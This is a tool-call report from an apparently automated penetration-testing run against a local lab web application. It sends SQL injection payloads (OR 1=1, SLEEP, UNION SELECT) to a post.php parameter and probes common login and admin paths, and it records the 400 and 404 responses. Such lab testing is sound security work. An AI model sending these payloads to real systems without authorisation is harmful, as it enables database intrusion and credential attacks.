# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-10
- **Identifier**: sql_injection_and_login_probe
- **Call ID**: 3IflkKghYXLoeABL8ailIzzoNEt

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32798
concurrent: 8
delay-seconds: 0
https: auto
max-body-size: 2048
method: GET
paths: |-
    /post.php?id=EternalBlue' OR 1=1--
    /post.php?id=EternalBlue' OR '1'='1
    /post.php?id=EternalBlue'; SLEEP(3)--
    /post.php?id=1 UNION SELECT 1,2,3
    /post.php?id=EternalBlue" OR "1"="1
    /login.php
    /register.php
    /admin.php
    /admin/login.php
    /admin/index.php
    /user/login
    /wp-login.php
    /post.php?id=EternalBlue&order=asc
    /post.php?id=EternalBlue&sort=1
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 14
[info] Concurrency: 8, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/14] /post.php?id=EternalBlue' OR 1=1-- -> Status: 400, Size: 302 bytes
[info] [5/14] /post.php?id=EternalBlue" OR "1"="1 -> Status: 400, Size: 302 bytes
[info] [6/14] /login.php -> Status: 404, Size: 274 bytes
[info] [3/14] /post.php?id=EternalBlue'; SLEEP(3)-- -> Status: 400, Size: 302 bytes
[info] [2/14] /post.php?id=EternalBlue' OR '1'='1 -> Status: 400, Size: 302 bytes
[info] [8/14] /admin.php -> Status: 404, Size: 274 bytes
[info] [4/14] /post.php?id=1 UNION SELECT 1,2,3 -> Status: 400, Size: 302 bytes
[info] [7/14] /register.php -> Status: 404, Size: 274 bytes
[info] [9/14] /admin/login.php -> Status: 404, Size: 274 bytes
[info] [10/14] /admin/index.php -> Status: 404, Size: 274 bytes
[info] [11/14] /user/login -> Status: 404, Size: 274 bytes
[info] [12/14] /wp-login.php -> Status: 404, Size: 274 bytes
[info] [13/14] /post.php?id=EternalBlue&order=asc -> Status: 200, Size: 7600 bytes
[info] [14/14] /post.php?id=EternalBlue&sort=1 -> Status: 200, Size: 7600 bytes
[info] === Batch Request Summary ===
[info] Total: 14, Success: 14, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-4117162465.txt
[info] === Batch HTTP Request Results ===
Total Requests: 14
Successful: 14
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /post.php?id=EternalBlue' OR 1=1--
Status: 400
Size: 302 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Date: Thu, 03 Dec 2026 08:07:25 GMT
Server: Apache/2.4.54 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 302

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 172.18.0.2 Port 80</address>
</body></html>


--- Request #5 ---
Path: /post.php?id=EternalBlue" OR "1"="1
Status: 400
Size: 302 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Date: Thu, 03 Dec 2026 08:07:25 GMT
Server: Apache/2.4.54 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 302

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 172.18.0.2 Port 80</address>
</body></html>


--- Request #6 ---
Path: /login.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:07:25 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>


--- Request #3 ---
Path: /post.php?id=EternalBlue'; SLEEP(3)--
Status: 400
Size: 302 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Date: Thu, 03 Dec 2026 08:07:25 GMT
Server: Apache/2.4.54 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 302

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 172.18.0.2 Port 80</address>
</body></html>


--- Request #2 ---
Path: /post.php?id=EternalBlue' OR '1'='1
Status: 400
Size: 302 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Date: Thu, 03 Dec 2026 08:07:25 GMT
Server: Apache/2.4.54 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 302

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 172.18.0.2 Port 80</address>
</body></html>


--- Request #8 ---
Path: /admin.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:07:25 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>


--- Request #4 ---
Path: /post.php?id=1 UNION SELECT 1,2,3
Status: 400
Size: 302 bytes
HTTPS: false
Response:
HTTP/1.1 400 Bad Request
Date: Thu, 03 Dec 2026 08:07:25 GMT
Server: Apache/2.4.54 (Debian)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 302

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 172.18.0.2 Port 80</address>
</body></html>


--- Request #7 ---
Path: /register.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:07:25 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>


--- Request #9 ---
Path: /admin/login.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:07:25 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>


--- Request #10 ---
Path: /admin/index.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:07:25 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>


--- Request #11 ---
Path: /user/login
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:07:25 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>


--- Request #12 ---
Path: /wp-login.php
Status: 404
Size: 274 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Date: Thu, 03 Dec 2026 08:07:25 GMT
Server: Apache/2.4.54 (Debian)
Content-Type: text/html; charset=iso-8859-1
Content-Length: 274

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
<hr>
<address>Apache/2.4.54 (Debian) Server at 127.0.0.1 Port 32798</address>
</body></html>


--- Request #13 ---
Path: /post.php?id=EternalBlue&order=asc
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:07:25 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
    <div class="container">
        <!-- Navbar content split into two halves with flexbox -->
        <div class="d-flex justify-content-between w-100">
            <!-- Left side with "Encoder64 Blog" -->
            <a class="navbar-brand" href="/index.php">Encoder64 Blog</a>

            <!-- Right side with navigation links and toggler button -->
            <div>
                <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-target="#navbarNavAltMarkup" aria-controls="navbarNavAltMarkup" aria-expanded="false" aria-label="Toggle navigation">
                    <span class="navbar-toggler-icon"></span>
                </button>
                <div class="collapse navbar-collapse justify-content-end" id="navbarNavAltMarkup">
                    <div class="navbar-nav">
                        <a class="nav-link active" aria-current="page" href="/index.php">Home</a>
                        <a class="nav-link" href="/about.php">About</a>
                        <a class="nav-link" href="/contact.php">Contact</a>
                    </div>
                </div>
            </div>
        </div>
    </div>
</nav>

    <!-- Header with Featured Post -->
    <header class="py-5 bg-light border-bottom mb-4">
        <div class="container">
            <div class="text-center my-5">
                <h1 class="fw-bolder">
                    EternalBlue: Understanding the Exploit                </h1>
                <p class="lead mb-3">
  
... (truncated)

--- Request #14 ---
Path: /post.php?id=EternalBlue&sort=1
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:07:25 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
    <div class="container">
        <!-- Navbar content split into two halves with flexbox -->
        <div class="d-flex justify-content-between w-100">
            <!-- Left side with "Encoder64 Blog" -->
            <a class="navbar-brand" href="/index.php">Encoder64 Blog</a>

            <!-- Right side with navigation links and toggler button -->
            <div>
                <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-target="#navbarNavAltMarkup" aria-controls="navbarNavAltMarkup" aria-expanded="false" aria-label="Toggle navigation">
                    <span class="navbar-toggler-icon"></span>
                </button>
                <div class="collapse navbar-collapse justify-content-end" id="navbarNavAltMarkup">
                    <div class="navbar-nav">
                        <a class="nav-link active" aria-current="page" href="/index.php">Home</a>
                        <a class="nav-link" href="/about.php">About</a>
                        <a class="nav-link" href="/contact.php">Contact</a>
                    </div>
                </div>
            </div>
        </div>
    </div>
</nav>

    <!-- Header with Featured Post -->
    <header class="py-5 bg-light border-bottom mb-4">
        <div class="container">
            <div class="text-center my-5">
                <h1 class="fw-bolder">
                    EternalBlue: Understanding the Exploit                </h1>
                <p class="lead mb-3">
  
... (truncated)


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /post.php?id=EternalBlue' OR 1=1--                 400      302       
[info] 5      /post.php?id=EternalBlue" OR "1"="1                400      302       
[info] 6      /login.php                                         404      274       
[info] 3      /post.php?id=EternalBlue'; SLEEP(3)--              400      302       
[info] 2      /post.php?id=EternalBlue' OR '1'='1                400      302       
[info] 8      /admin.php                                         404      274       
[info] 4      /post.php?id=1 UNION SELECT 1,2,3                  400      302       
[info] 7      /register.php                                      404      274       
[info] 9      /admin/login.php                                   404      274       
[info] 10     /admin/index.php                                   404      274       
[info] 11     /user/login                                        404      274       
[info] 12     /wp-login.php                                      404      274       
[info] 13     /post.php?id=EternalBlue&order=asc                 200      7600      
[info] 14     /post.php?id=EternalBlue&sort=1                    200      7600      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
